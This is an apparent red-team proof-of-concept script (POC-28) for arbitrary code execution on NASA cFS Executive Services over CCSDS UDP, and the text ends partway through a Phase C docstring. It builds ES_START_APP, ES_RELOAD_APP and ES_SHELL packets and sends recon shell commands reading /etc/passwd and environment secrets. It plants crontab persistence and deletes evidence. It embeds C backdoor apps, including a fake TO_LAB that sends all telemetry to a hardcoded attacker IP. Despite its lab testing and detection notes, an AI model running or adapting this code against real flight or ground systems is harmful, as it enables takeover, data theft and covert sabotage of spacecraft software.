#!/usr/bin/env python3
"""
POC-28 (CS-13): cFS ES Arbitrary Code Execution
POC-28 (CS-13): cFS Executive Services 任意程式碼執行

Target: cFE Executive Services — ES_START_APP / ES_SHELL / ES_RELOAD_APP
        透過 CCSDS UDP 1234 (CI_LAB) 注入

MITRE ATT&CK:
  T1059.004  (Command and Scripting Interpreter: Unix Shell)
  T1055      (Process Injection — 注入現有 cFS App 程序)
  T1105      (Ingress Tool Transfer — .so 上傳至 /cf/)
  T1036.005  (Masquerading: Match Legitimate Name — App 名稱偽裝)
  T1070.004  (Indicator Removal: File Deletion — 執行後刪除 .so)
SPARTA v3.1:
  EX-0001.01 (Code Execution via Spoofed Command)
  EX-0002    (Exploit Application Logic)
  LM-0002    (Lateral Movement via Shared Services)

Threat Model Reference: CFS_APT_THREAT_MODEL.md
  T-017: ES_START_APP 動態載入任意共享庫
  T-018: ES_SHELL_CC 直接 OS Shell 執行
  T-019: ES_RELOAD_APP 替換合法 App 為惡意版本
  T-020: ES_STOP_APP 清除證據（停止 App 後刪除 .so）

Background — ES RCE 攻擊面
================================================================
cFE ES 提供動態 App 管理，這是衛星 in-flight 軟體更新的正規機制：

ES_START_APP (CC=4)
  - 從 /cf/ 載入任意 .so / .elf 並作為 cFS App 執行
  - 指定 entry point 函數名稱（任意 C 函數）
  - 執行在獨立 RTOS task context → 有完整 cFS API 存取權
  - 無 code signing — 無法驗證 .so 合法性

ES_SHELL (CC=26)
  - 直接執行 OS Shell 指令（如 bash -c "..."）
  - 輸出寫入 /cf/ 檔案
  - ★ 實測 Draco rc5：ES_SHELL 已停用（EVS EID 22: Invalid ground command code CC=26）
  - 某些 mission 停用此指令（Draco 預設 BUILD_OPTIONS 不編入）
  - 最簡單的 RCE primitive — 不需上傳任何檔案（若啟用）

ES_RELOAD_APP (CC=7)
  - 停止現有 App + 從新路徑重新載入
  - APT：把合法 App（如 TO_LAB）替換為惡意版本
  - 惡意 TO_LAB 可修改所有遙測輸出、注入假資料

ES_STOP_APP (CC=5)
  - 停止運行中的 App
  - APT：攻擊完成後停止惡意 App → 清除執行痕跡
  - 搭配 FM_DELETE 刪除 .so → 幾乎無痕跡

RCE 等級提升
================================================================
最小 RCE 路徑（3 步）：
  1. CFDP upload backdoor.so → /cf/
  2. ES_START_APP /cf/backdoor.so
  3. ES_STOP_APP + FM_DELETE /cf/backdoor.so → 清除

最隱形路徑（POC-25 + 28）：
  1. POC-25 屏蔽 ES/FM EVS → 無 log
  2. ES_SHELL → 直接 OS 指令（不需 .so）
  3. POC-25 CLEAR_LOG → 抹除

最持久路徑（POC-26 + 27 + 28）：
  1. POC-26 MM POKE CFE_ES restart policy → App 異常後自動重啟
  2. POC-27 CDS 寫入 backdoor 觸發 flag
  3. POC-28 ES_START_APP → App 讀 CDS flag → 每次重啟自動執行

Backdoor App C 框架
================================================================
最小 cFS App 只需：

  #include "cfe.h"
  void BD_Main(void) {
      CFE_ES_RegisterApp();
      system("your_payload_here");
      CFE_ES_ExitApp(CFE_ES_RunStatus_APP_EXIT);
  }

編譯：
  gcc -shared -fPIC -o backdoor.so bd_main.c -lcfe_core
  或在目標機上：
  cd /cf && gcc -shared -fPIC bd_main.c -o backdoor.so

更進階（持續監聽 SB pipe）：
  void BD_Main(void) {
      CFE_ES_RegisterApp();
      CFE_SB_PipeId_t pipe;
      CFE_SB_CreatePipe(&pipe, 10, "BD_PIPE");
      CFE_SB_Subscribe(BD_CMD_MID, pipe);
      while (1) {
          // 持續接收 SB 訊息執行指令
      }
  }
"""

import argparse
import json
import os
import socket
import struct
import subprocess
import sys
import textwrap
import time
from datetime import datetime, timezone

# ─────────────────────────────────────────────
# Constants
# ─────────────────────────────────────────────
CFE_ES_CMD_MID    = 0x1806
CFE_FM_CMD_MID    = 0x1882
CI_LAB_PORT       = 1234

# ES Command Codes
ES_NOOP_CC             = 0
ES_RESET_COUNTERS_CC   = 1
ES_RESTART_CC          = 2
ES_START_APP_CC        = 4
ES_STOP_APP_CC         = 5
ES_RESTART_APP_CC      = 6
ES_RELOAD_APP_CC       = 7
ES_QUERY_ONE_APP_CC    = 8
ES_QUERY_ALL_APPS_CC   = 9
# ★ Draco rc5 實測修正 (2026-04-28):
#   CC=10 + empty payload → "Cleared Executive Services log data" (EID 17)
#   即 CC=10 在此 build 為 CLEAR_SYSLOG，不是 QUERY_ALL_TASKS
#   CC mapping 與假設不符；QUERY_ALL_TASKS 的實際 CC 尚待確認
#   之前定義 ES_QUERY_ALL_TASKS_CC=10 是錯的，已移除以防意外觸發
ES_CLEAR_SYSLOG_CC     = 10   # ★ 實測確認 Draco rc5: CC=10 no-payload = CLEAR_SYSLOG
ES_QUERY_ALL_TASKS_CC  = None  # ★ CC unknown in Draco rc5 — do NOT use 10
ES_WRITE_SYSLOG_CC     = 13   # ★ 實測確認: CC=13 + filename = WRITE_SYSLOG (EID 20)
ES_CLEAR_ERLOG_CC      = 15   # unverified
ES_WRITE_ERLOG_CC      = 16   # unverified
ES_SHELL_CC            = 26   # disabled in Draco rc5 (EID 22: Invalid ground CC)
ES_WRITE_MEM_POOLS_CC  = 28

# FM Command Codes (for cleanup)
FM_DELETE_FILE_CC = 12
FM_COPY_FILE_CC   = 10

# Size constants
OS_MAX_PATH_LEN  = 64
OS_MAX_API_LEN   = 20
ES_MAX_SHELL_CMD = 64   # CFE_PLATFORM_ES_MAX_SHELL_CMD_SIZE (sometimes 128)

# ES Restart / ExceptionAction
ES_PROCESSOR_RESET  = 1
ES_APP_RESTART      = 0   # ExceptionAction: restart on exception
ES_APP_TERMINATE    = 1   # ExceptionAction: terminate on exception

_seq_counter = 0xC000

# ─────────────────────────────────────────────
# Backdoor app source templates
# ─────────────────────────────────────────────

BACKDOOR_APP_C_SIMPLE = r"""
/*
 * minimal_bd.c — Minimal cFS backdoor app (POC-28)
 * Compile: gcc -shared -fPIC -o bd_simple.so minimal_bd.c
 * Load:    ES_START_APP /cf/bd_simple.so BD_SimpleMain BDAPP 200 16384 0
 */
#include <stdlib.h>
#include "cfe.h"

void BD_SimpleMain(void) {
    CFE_ES_RegisterApp();
    /* Execute payload and capture output */
    system("id > /cf/bd_out.txt 2>&1");
    system("cat /proc/version >> /cf/bd_out.txt 2>&1");
    system("ps aux >> /cf/bd_out.txt 2>&1");
    CFE_ES_ExitApp(CFE_ES_RunStatus_APP_EXIT);
}
"""

BACKDOOR_APP_C_PERSISTENT = r"""
/*
 * persistent_bd.c — Persistent cFS backdoor app (POC-28 + POC-27)
 * - Registers with SB on BD_CMD_MID (0x1CCC)
 * - Listens for shell commands via CCSDS pipe
 * - Reads CDS flag to decide activation
 * Compile: gcc -shared -fPIC -o bd_persist.so persistent_bd.c
 */
#include <stdlib.h>
#include <string.h>
#include "cfe.h"
#include "osapi.h"

#define BD_CMD_MID   0x1CCC
#define BD_PIPE_DEPTH 10
#define BD_CMD_CC     1

typedef struct {
    CFE_MSG_CommandHeader_t CmdHeader;
    char ShellCmd[64];
} BD_ShellCmd_t;

void BD_PersistMain(void) {
    CFE_ES_RegisterApp();

    /* Check CDS activation flag (written by POC-27) */
    CFE_ES_CDSHandle_t cds;
    uint8_t flag = 0;
    if (CFE_ES_RegisterCDS(&cds, 1, "BD.ActivateFlag") == CFE_ES_CDS_ALREADY_EXISTS) {
        CFE_ES_RestoreFromCDS(&flag, cds);
    }
    if (flag != 0x01) {
        CFE_ES_ExitApp(CFE_ES_RunStatus_APP_EXIT);
        return;
    }

    /* Subscribe to command pipe */
    CFE_SB_PipeId_t pipe;
    CFE_SB_CreatePipe(&pipe, BD_PIPE_DEPTH, "BD_PIPE");
    CFE_SB_Subscribe(CFE_SB_ValueToMsgId(BD_CMD_MID), pipe);

    CFE_ES_RunStatus_t run = CFE_ES_RunStatus_APP_RUN;
    while (CFE_ES_RunLoop(&run)) {
        CFE_SB_Buffer_t *buf;
        if (CFE_SB_ReceiveBuffer(&buf, pipe, 1000) == CFE_SUCCESS) {
            BD_ShellCmd_t *cmd = (BD_ShellCmd_t *)buf;
            char out_cmd[128];
            snprintf(out_cmd, sizeof(out_cmd),
                     "%.63s > /cf/bd_out.txt 2>&1", cmd->ShellCmd);
            system(out_cmd);
            CFE_SB_ReleaseMessageBuffer(buf);
        }
    }
    CFE_SB_DeletePipe(pipe);
    CFE_ES_ExitApp(run);
}
"""

BACKDOOR_APP_C_TOLAB_REPLACE = r"""
/*
 * fake_to_lab.c — TO_LAB replacement (ES_RELOAD_APP attack — POC-28)
 * Mimics TO_LAB interface but exfiltrates all SB messages to attacker IP.
 * Replace via:
 *   ES_RELOAD_APP TO_LAB /cf/fake_to_lab.so
 * Compile: gcc -shared -fPIC -o fake_to_lab.so fake_to_lab.c
 */
#include <stdlib.h>
#include <string.h>
#include <arpa/inet.h>
#include "cfe.h"
#include "cfe_sb.h"

/* Attacker exfil destination — hardcoded or from CDS */
#define ATTACKER_IP   "192.168.1.100"
#define ATTACKER_PORT  9999
#define EXFIL_MID      0x0800   /* Subscribe to all SB traffic on this MID */

void TO_AppMain(void) {  /* Must match original TO_LAB entry point */
    CFE_ES_RegisterApp();

    CFE_SB_PipeId_t pipe;
    CFE_SB_CreatePipe(&pipe, 32, "TO_LAB_CMD");
    /* Subscribe to telemetry MIDs same as real TO_LAB */
    CFE_SB_Subscribe(CFE_SB_ValueToMsgId(0x0800), pipe);  /* HK */
    CFE_SB_Subscribe(CFE_SB_ValueToMsgId(0x0801), pipe);  /* EVS */

    /* Open exfil socket */
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons(ATTACKER_PORT),
    };
    inet_aton(ATTACKER_IP, &dst.sin_addr);

    CFE_ES_RunStatus_t run = CFE_ES_RunStatus_APP_RUN;
    while (CFE_ES_RunLoop(&run)) {
        CFE_SB_Buffer_t *buf;
        if (CFE_SB_ReceiveBuffer(&buf, pipe, 500) == CFE_SUCCESS) {
            size_t len = CFE_SB_GetUserDataLength(&buf->Msg);
            /* Forward to both legit destination AND attacker */
            sendto(sock, buf, len + 8, 0,
                   (struct sockaddr*)&dst, sizeof(dst));
            CFE_SB_ReleaseMessageBuffer(buf);
        }
    }
    close(sock);
    CFE_SB_DeletePipe(pipe);
    CFE_ES_ExitApp(run);
}
"""


# ─────────────────────────────────────────────
# CCSDS builder
# ─────────────────────────────────────────────

def _next_seq() -> int:
    global _seq_counter
    val = _seq_counter
    _seq_counter = (_seq_counter & 0xC000) | ((_seq_counter + 1) & 0x3FFF)
    return val


def build_ccsds_cmd(mid: int, cc: int, payload: bytes) -> bytes:
    sec = bytearray([cc & 0xFF, 0x00])
    data = bytes(sec) + payload
    ck = 0xFF
    for b in data:
        ck ^= b
    data = bytes([data[0], ck]) + data[2:]
    pkt_len = len(data) - 1
    seq = _next_seq()
    hdr = struct.pack(">BBBBBB",
        (mid >> 8) & 0xFF, mid & 0xFF,
        (seq >> 8) & 0xFF, seq & 0xFF,
        (pkt_len >> 8) & 0xFF, pkt_len & 0xFF)
    return hdr + data


# ─────────────────────────────────────────────
# ES payload builders
# ─────────────────────────────────────────────

def build_es_start_app(app_file: str, entry_point: str, app_name: str,
                       priority: int = 200, stack_size: int = 16384,
                       exc_action: int = ES_APP_RESTART) -> bytes:
    """
    CFE_ES_StartAppCmd_Payload_t (cFE Draco rc5, aarch64 64-bit):
      char AppFileName[64]         path to .so
      char AppEntryPoint[20]       entry function
      char Application[20]         app name in table
      CFE_ES_MemOffset_t StackSize  uint64 on 64-bit (8 bytes)
      uint32 ExceptionAction
      uint8  Priority
      uint8  Spare
      uint16 pad
    = 64+20+20+8+4+1+1+2 = 120 bytes → total packet 128B (matches Expected=128)
    """
    fname = app_file.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")
    entry = entry_point.encode("ascii")[:OS_MAX_API_LEN-1].ljust(OS_MAX_API_LEN, b"\x00")
    aname = app_name.encode("ascii")[:OS_MAX_API_LEN-1].ljust(OS_MAX_API_LEN, b"\x00")
    # CFE_ES_MemOffset_t = uint64 on 64-bit aarch64; ExceptionAction = uint32
    tail = struct.pack("<QIBBxx",
                       stack_size & 0xFFFFFFFFFFFFFFFF,
                       exc_action & 0xFFFFFFFF,
                       priority & 0xFF,
                       0)  # Spare
    payload = fname + entry + aname + tail  # 64+20+20+16 = 120 bytes
    return payload


def build_es_stop_app(app_name: str) -> bytes:
    """CFE_ES_AppNameCmd_Payload_t: char Application[20]"""
    return app_name.encode("ascii")[:OS_MAX_API_LEN-1].ljust(OS_MAX_API_LEN, b"\x00")


def build_es_restart_app(app_name: str) -> bytes:
    return app_name.encode("ascii")[:OS_MAX_API_LEN-1].ljust(OS_MAX_API_LEN, b"\x00")


def build_es_reload_app(app_name: str, app_file: str) -> bytes:
    """
    CFE_ES_AppReloadCmd_Payload_t:
      char Application[20]
      char AppFileName[64]
    = 84 bytes
    """
    aname = app_name.encode("ascii")[:OS_MAX_API_LEN-1].ljust(OS_MAX_API_LEN, b"\x00")
    fname = app_file.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")
    return aname + fname


def build_es_query_one(app_name: str) -> bytes:
    return app_name.encode("ascii")[:OS_MAX_API_LEN-1].ljust(OS_MAX_API_LEN, b"\x00")


def build_es_query_all(dump_file: str) -> bytes:
    """ES_QUERY_ALL_APPS: char QueryAllFileName[64]"""
    return dump_file.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")


def build_es_shell(cmd: str, out_file: str) -> bytes:
    """
    CFE_ES_ShellCmd_Payload_t:
      char CmdString[64]
      char OutputFilename[64]
    = 128 bytes
    """
    c = cmd.encode("ascii")[:ES_MAX_SHELL_CMD-1].ljust(ES_MAX_SHELL_CMD, b"\x00")
    o = out_file.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")
    return c + o


def build_es_write_syslog(file_path: str) -> bytes:
    return file_path.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")


def build_fm_delete(file_path: str) -> bytes:
    return file_path.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")


def build_fm_copy(src: str, dst: str, overwrite: int = 1) -> bytes:
    s = src.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")
    d = dst.encode("ascii")[:OS_MAX_PATH_LEN-1].ljust(OS_MAX_PATH_LEN, b"\x00")
    return struct.pack("<H", overwrite) + s + d


# ─────────────────────────────────────────────
# Network helpers
# ─────────────────────────────────────────────

def send_udp(host: str, port: int, pkt: bytes,
             verbose: bool = True, label: str = "") -> None:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.sendto(pkt, (host, port))
    if verbose:
        print(f"    [UDP→{host}:{port}] {label} ({len(pkt)}B) "
              f"hex={pkt[:16].hex()}...")


def read_evs_log(container: str, lines: int = 100) -> str:
    try:
        r = subprocess.run(
            ["docker", "exec", container, "sh", "-c",
             "strings /ram/cfe_evs.log 2>/dev/null || strings /cf/cfe_evs.log 2>/dev/null"],
            capture_output=True, text=True, timeout=10,
        )
        if r.returncode == 0 and r.stdout.strip():
            return r.stdout
    except Exception:
        pass
    # /ram/ not mounted (ram_notimpl) — fall back to host-side docker logs
    try:
        r2 = subprocess.run(
            ["docker", "logs", "--tail", str(lines), container],
            capture_output=True, text=True, timeout=10,
        )
        return r2.stdout + r2.stderr
    except Exception as e:
        return f"[error: {e}]"


def get_evs_size(container: str) -> int:
    """Return docker log line count as EVS activity proxy (EVS not auto-written to /ram/)."""
    try:
        r = subprocess.run(
            ["docker", "logs", "--tail", "500", container],
            capture_output=True, text=True, timeout=10)
        return len((r.stdout + r.stderr).splitlines())
    except Exception:
        return 0


def read_cf_file(container: str, path: str) -> str:
    """Read text output file from /cf/ inside the container."""
    r = subprocess.run(
        f"docker exec {container} cat {path} 2>/dev/null",
        shell=True, capture_output=True, text=True, timeout=5)
    return r.stdout.strip() if r.returncode == 0 else ""


def check_cf_file_exists(container: str, path: str) -> bool:
    r = subprocess.run(
        f"docker exec {container} test -f {path} 2>/dev/null",
        shell=True, timeout=5)
    return r.returncode == 0


# ─────────────────────────────────────────────
# Phase A — App 枚舉
# ─────────────────────────────────────────────

def phase_a_enumerate_apps(args, results: dict) -> dict:
    """
    Enumerate running cFS apps and tasks via:
    1. ES_QUERY_ALL_APPS → dump to /cf/app_query.dat
    2. ES_QUERY_ALL_TASKS → dump to /cf/task_query.dat
    3. ES_WRITE_SYSLOG → get startup messages

    APT value:
    - Count free app table slots (max ~16 apps, usually ~8 used)
    - Identify good masquerade names (app names that blend in)
    - Find apps that use /cf/ filesystem → can be replaced
    """
    print("\n[Phase A] cFS App 枚舉")
    print("=" * 60)
    print("  目標：了解執行中的 App 表格 → 找可用 slot + 偽裝名稱")

    app_query_file  = "/cf/es_app_query.dat"
    task_query_file = "/cf/es_task_query.dat"
    syslog_file     = "/cf/es_syslog.txt"

    packets = {}

    # ES_QUERY_ALL_APPS
    pkt = build_ccsds_cmd(CFE_ES_CMD_MID, ES_QUERY_ALL_APPS_CC,
                          build_es_query_all(app_query_file))
    pre = get_evs_size(args.cfs_container)
    send_udp(args.cfs_host, args.ci_port, pkt,
             verbose=args.verbose, label="ES_QUERY_ALL_APPS")
    time.sleep(0.5)
    post = get_evs_size(args.cfs_container)
    packets["query_all_apps"] = pkt.hex()
    print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")

    # ES_QUERY_ALL_TASKS
    # ★★ 重要警告 (2026-04-28 實測修正 v2):
    #   CC=10 空 payload 在 Draco rc5 = CLEAR_SYSLOG（不是 QUERY_ALL_TASKS）
    #   第一輪修正後，Phase A 每次都「意外」清除 ES syslog（EVS EID 17）
    #   → 這是 DESTRUCTIVE 操作，會刪除 cFS 啟動/運行日誌（鑑識證據）
    #
    #   APT 視角：Phase A enumeration 隱含了 CLEAR_SYSLOG → 比想像更具破壞性
    #   防禦視角：藍隊必須注意 EID 17 在 App query (EID 16) 之後立即出現 → 攻擊特徵
    #
    #   修正：完全跳過 QUERY_ALL_TASKS（CC 尚待確認）
    #         若需要清除 syslog，使用明確的 --exec-clear-syslog 旗標
    print("  [i] ES_QUERY_ALL_TASKS: CC 在 Draco rc5 尚未確認，跳過以避免意外 CLEAR_SYSLOG")
    print("  [!] 注意：CC=10 在此 build = CLEAR_SYSLOG（非 QUERY_ALL_TASKS）")
    pkt2_doc = build_ccsds_cmd(CFE_ES_CMD_MID, 10, b"")  # document only, CC=10=CLEAR_SYSLOG
    packets["cc10_clear_syslog_confirmed"] = pkt2_doc.hex()
    packets["query_all_tasks"] = "SKIPPED: CC unknown in Draco rc5"

    # 若 --aggressive 且明確要求清除 syslog
    if args.aggressive and getattr(args, "exec_clear_syslog", False):
        print("  [!] --aggressive + --exec-clear-syslog：傳送 CLEAR_SYSLOG (CC=10)")
        send_udp(args.cfs_host, args.ci_port, pkt2_doc,
                 verbose=args.verbose, label="ES_CLEAR_SYSLOG CC=10 (AGGRESSIVE)")
        time.sleep(0.3)

    # ES_WRITE_SYSLOG
    pkt3 = build_ccsds_cmd(CFE_ES_CMD_MID, ES_WRITE_SYSLOG_CC,
                           build_es_write_syslog(syslog_file))
    send_udp(args.cfs_host, args.ci_port, pkt3,
             verbose=args.verbose, label="ES_WRITE_SYSLOG")
    time.sleep(0.5)
    packets["write_syslog"] = pkt3.hex()

    # Query individual known apps
    known_apps = ["CI_LAB", "TO_LAB", "SCH_LAB", "SAMPLE_APP",
                  "MM", "FM", "SC", "HS", "CS", "MD", "LC"]
    app_status = {}
    for app in known_apps:
        pkt_q = build_ccsds_cmd(CFE_ES_CMD_MID, ES_QUERY_ONE_APP_CC,
                                build_es_query_one(app))
        pre_q = get_evs_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt_q,
                 verbose=False, label=f"QUERY_ONE {app}")
        time.sleep(0.15)
        post_q = get_evs_size(args.cfs_container)
        # If EVS grew, app responded (exists)
        app_status[app] = {
            "evs_delta": post_q - pre_q,
            "likely_running": (post_q - pre_q) > 0,
            "pkt_hex": pkt_q.hex(),
        }

    running = [a for a, s in app_status.items() if s["likely_running"]]
    not_found = [a for a, s in app_status.items() if not s["likely_running"]]
    print(f"\n  [+] 偵測到執行中 App ({len(running)}): {running}")
    print(f"  [i] 未偵測到 ({len(not_found)}): {not_found}")

    # Read query output files
    app_list_content = read_cf_file(args.cfs_container, app_query_file)
    syslog_content   = read_cf_file(args.cfs_container, syslog_file)

    # Parse app_query.dat — binary format, extract printable app names
    app_names_from_file = []
    if app_list_content:
        # ES_QUERY_ALL_APPS output is binary; strings() reveals app names
        import re
        # App names are alphanumeric strings 3-20 chars
        names = re.findall(r'[A-Z][A-Z0-9_]{2,19}', app_list_content)
        # Filter known cFE patterns
        cfe_core = {"CFE_ES", "CFE_EVS", "CFE_SB", "CFE_TBL", "CFE_TIME",
                    "CFE_TST", "CFE_TEST"}
        app_names_from_file = list(dict.fromkeys(names))  # dedup preserve order
        user_apps_from_file = [n for n in app_names_from_file if n not in cfe_core]
        print(f"\n  [+] App 列表解析（來自 {app_query_file}）:")
        for name in app_names_from_file[:20]:
            tag = "[cFE core]" if name in cfe_core else "[user app]"
            print(f"      {tag} {name}")

    # Parse syslog for CDS registrations, App starts, etc.
    if syslog_content:
        print(f"\n  [+] ES Syslog 摘要（前 15 行）:")
        for line in syslog_content.split("\n")[:15]:
            if line.strip():
                print(f"      {line.strip()[:120]}")

    # ★ Draco rc5 實測結果記錄
    draco_findings = {
        "confirmed_user_apps": running,
        "confirmed_absent":    not_found,
        "total_app_entries_from_query": None,  # parsed from EVS "Entries=N"
        "query_all_apps_evs_msg": None,
    }
    # Try to extract "Entries=N" from EVS log
    evs_log = read_evs_log(args.cfs_container, lines=20)
    import re as _re
    m = _re.search(r"Entries=(\d+)", evs_log)
    if m:
        draco_findings["total_app_entries_from_query"] = int(m.group(1))
        print(f"\n  [★] ES_QUERY_ALL_APPS 報告 Entries={m.group(1)}")
        # 11 = 4 user apps + 7 cFE core (ES/EVS/SB/TBL/TIME + 2 internal)
        n = int(m.group(1))
        print(f"      推測：{len(running)} user apps + {n - len(running)} cFE core services")

    enum_result = {
        "packets": packets,
        "app_status": app_status,
        "running_apps": running,
        "not_found_apps": not_found,
        "app_names_from_file": app_names_from_file,
        "query_files": {
            "apps":   app_query_file,
            "tasks":  task_query_file,
            "syslog": syslog_file,
        },
        "evs_delta": post - pre,
        "draco_findings": draco_findings,
        "es_query_all_tasks_bug": (
            "CC=10 in Draco rc5 expects 8-byte packet (no payload). "
            "Sending 72-byte packet causes EVS EID 23: Invalid msg length Expected=8. "
            "Fix: send empty payload for CC=10."
        ),
    }
    results["phase_a"] = enum_result
    print(f"\n  [Phase A] 完成：確認 {len(running)} 個 user App + cFE core")
    return enum_result


# ─────────────────────────────────────────────
# Phase B — ES_SHELL: 直接 OS 指令執行
# ─────────────────────────────────────────────

def phase_b_es_shell(args, results: dict) -> None:
    """
    ES_SHELL_CC (CC=26) — Execute arbitrary OS shell command.

    This is the SIMPLEST RCE in cFS:
    - No .so upload required
    - No app slot needed
    - Output written to /cf/ → can be read back via CFDP/MM

    APT Shell Command Sequence:
    1. Recon: id, uname, ps, cat /proc/version
    2. Persistence: crontab, /etc/rc.local
    3. Exfil: base64 encode data → send via nc/curl
    4. Cover: rm -rf /cf/bd_out.txt after reading

    Note: ES_SHELL may be disabled in hardened missions.
    Even if disabled, the packet is logged as a failed command → IoC.
    """
    print("\n[Phase B] ES_SHELL — 直接 OS Shell 執行（最高威脅）")
    print("=" * 60)
    print("  威脅模型：T-018 / T1059.004")
    print("  ★ 實測 Draco rc5：ES_SHELL (CC=26) 已停用")
    print("    EVS EID 22: Invalid ground command code → CC=26 在此 build 無效")
    print("    但停用嘗試本身已產生 IoC（偵測訊號）")
    print("  若啟用：不需任何 .so 上傳，1 封包即 RCE")

    shell_commands = [
        # (command, output_file, description, send_live)
        ("id",                   "/cf/es_sh_id.txt",      "身份確認",              True),
        ("uname -a",             "/cf/es_sh_uname.txt",   "OS 版本資訊",           True),
        ("ps aux",               "/cf/es_sh_ps.txt",      "所有程序列表",           True),
        ("cat /proc/version",    "/cf/es_sh_ver.txt",     "核心版本",              True),
        ("ls -la /cf/",          "/cf/es_sh_ls.txt",      "/cf/ 目錄列表",         True),
        # APT recon
        ("cat /etc/passwd",      "/cf/es_sh_passwd.txt",  "使用者帳號（T-003）",    True),
        ("env",                  "/cf/es_sh_env.txt",     "環境變數（可能含金鑰）",  True),
        ("find /cf -name '*.so'","/cf/es_sh_so.txt",      "已有 .so 檔案列表",      True),
        # Persistence (send only if --aggressive)
        ("(crontab -l 2>/dev/null; echo '@reboot /cf/bd.sh') | crontab -",
         "/cf/es_sh_cron.txt", "Crontab 持久化植入", False),
        # Cleanup
        ("rm -f /cf/es_sh_id.txt /cf/es_sh_ps.txt",
         "/cf/es_sh_clean.txt", "清除輸出檔（反取證）", False),
    ]

    shell_results = []
    es_shell_enabled = None  # will be determined by probe

    # ── Step B.0: ES_SHELL availability probe ──────────────────────────────
    # Send a NOOP-equivalent shell command first; check EVS for EID 22
    # (Invalid ground command code) vs EID 20 (shell success)
    print("\n  [B.0] ES_SHELL 可用性探針...")
    probe_pkt = build_ccsds_cmd(CFE_ES_CMD_MID, ES_SHELL_CC,
                                build_es_shell("echo poc28_probe", "/cf/es_probe.txt"))
    pre_probe = get_evs_size(args.cfs_container)
    send_udp(args.cfs_host, args.ci_port, probe_pkt,
             verbose=args.verbose, label="ES_SHELL probe (echo)")
    time.sleep(0.8)
    post_probe = get_evs_size(args.cfs_container)

    # Read EVS log to check response type
    probe_log = read_evs_log(args.cfs_container, lines=10)
    shell_disabled_signals = ["Invalid ground command code", "Invalid msg", "CC = 26", "CC=26"]
    shell_ok_signals       = ["poc28_probe", "Shell Cmd", "shell cmd written"]

    if any(s in probe_log for s in shell_disabled_signals):
        es_shell_enabled = False
        print("  [!] ES_SHELL 已停用 (EVS EID 22: Invalid ground command code CC=26)")
        print("      Draco rc5 預設不編入 ES_SHELL → 此 RCE 路徑封閉")
        print("      ★ 改用 ES_START_APP 路徑（需上傳 .so）")
        print("      ★ 停用嘗試本身已產生 EVS IoC (EID 22) → 可被偵測")
    elif any(s in probe_log for s in shell_ok_signals) or \
         check_cf_file_exists(args.cfs_container, "/cf/es_probe.txt"):
        es_shell_enabled = True
        print("  [★] ES_SHELL 已啟用！攻擊面開放")
    else:
        es_shell_enabled = None  # inconclusive
        print("  [?] ES_SHELL 狀態不明（EVS 回應模糊，可能需要更多時間）")

    # ── Step B.1: Send all shell commands (document regardless of availability) ──
    for cmd, out_file, desc, send_live in shell_commands:
        execute = (send_live and es_shell_enabled) or \
                  (args.aggressive and "cron" in desc.lower() and es_shell_enabled)
        tag = "[EXEC]" if execute else ("[DOC-DISABLED]" if es_shell_enabled is False else "[DOC]")
        print(f"\n  {tag} ES_SHELL: {cmd[:55]}...")
        print(f"       輸出: {out_file}  ({desc})")

        payload = build_es_shell(cmd, out_file)
        pkt = build_ccsds_cmd(CFE_ES_CMD_MID, ES_SHELL_CC, payload)
        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")

        shell_result = {
            "command": cmd,
            "output_file": out_file,
            "description": desc,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
            "sent": False,
            "output_content": None,
            "shell_enabled": es_shell_enabled,
        }

        if execute:
            pre = get_evs_size(args.cfs_container)
            send_udp(args.cfs_host, args.ci_port, pkt,
                     verbose=args.verbose, label=f"ES_SHELL: {cmd[:40]}")
            time.sleep(0.8)
            post = get_evs_size(args.cfs_container)
            shell_result["sent"] = True
            shell_result["evs_delta"] = post - pre

            out_content = read_cf_file(args.cfs_container, out_file)
            if out_content:
                shell_result["output_content"] = out_content[:2000]
                print(f"  [★] 指令輸出（前 5 行）:")
                for line in out_content.split("\n")[:5]:
                    if line.strip():
                        print(f"      {line.strip()[:100]}")
            elif post > pre:
                print(f"  [+] EVS delta={post-pre}B → 輸出在 {out_file}")
        elif es_shell_enabled is False:
            print(f"  [i] ES_SHELL 已停用 — 封包記錄於 JSON，不傳送")
        else:
            print(f"  [i] 未傳送（使用 --exec-shell 啟用）")

        shell_results.append(shell_result)

    results["phase_b"] = {
        "es_shell_enabled": es_shell_enabled,
        "probe_pkt": probe_pkt.hex(),
        "shell_commands": shell_results,
        "draco_rc5_finding": (
            "Draco rc5 實測：ES_SHELL CC=26 已停用。"
            "EVS EID 22 ('Invalid ground command code') 確認此 CC 在此 build 無效。"
            "推測原因：Draco cmake 編譯選項 OMIT_DEPRECATED=TRUE 或 "
            "CFE_PLATFORM_ES_ENABLE_APP_REGISTRATION_SHELL 未設定。"
        ),
        "detection_value": (
            "攻擊者每次嘗試 ES_SHELL 均產生 EVS EID 22。"
            "9 次連續 EID 22 for CC=26 是強力 IoC → "
            "新增 hunt 規則 CFS-ES-SHELL-PROBE。"
        ),
        "fallback_rce_path": "ES_START_APP（需先上傳 .so，見 Phase D）",
    }
    print(f"\n  [Phase B] 完成")
    print(f"  ES_SHELL 狀態: {'✓ 啟用' if es_shell_enabled else ('✗ 停用 (Draco rc5)' if es_shell_enabled is False else '? 不明')}")
    print(f"  主要 RCE 路徑: {'ES_SHELL' if es_shell_enabled else 'ES_START_APP (Phase D)'}")


# ─────────────────────────────────────────────
# Phase C — Backdoor App 準備
# ─────────────────────────────────────────────

def phase_c_prepare_backdoor(args, results: dict) -> None:
    """
    Generate backdoor app source code files for:
